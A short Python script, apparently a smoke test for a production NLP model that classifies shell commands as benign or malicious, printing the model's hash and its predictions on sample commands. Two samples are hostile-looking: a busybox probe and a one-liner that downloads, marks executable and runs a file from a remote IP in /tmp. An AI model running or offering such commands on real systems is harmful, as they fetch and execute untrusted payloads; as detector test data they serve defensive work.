"""운영 2차 AI 모델 동작 확인 (AWS: cd ~ && venv/bin/python check_nlp.py)"""
import hashlib, os
from nlp_judge import predict, MODEL_DIR, MODEL_FILE
p = os.path.join(MODEL_DIR, MODEL_FILE)
print('model', p, hashlib.md5(open(p, 'rb').read()).hexdigest())
for c in ['ls -la', 'uname -a', 'cat /proc/mounts; /bin/busybox ABCD1234', 'cd /tmp; wget http://198.51.100.7/x; chmod +x x; ./x',
          'git status', 'sudo apt install ncdu']:
    print(predict(c), '|', c)

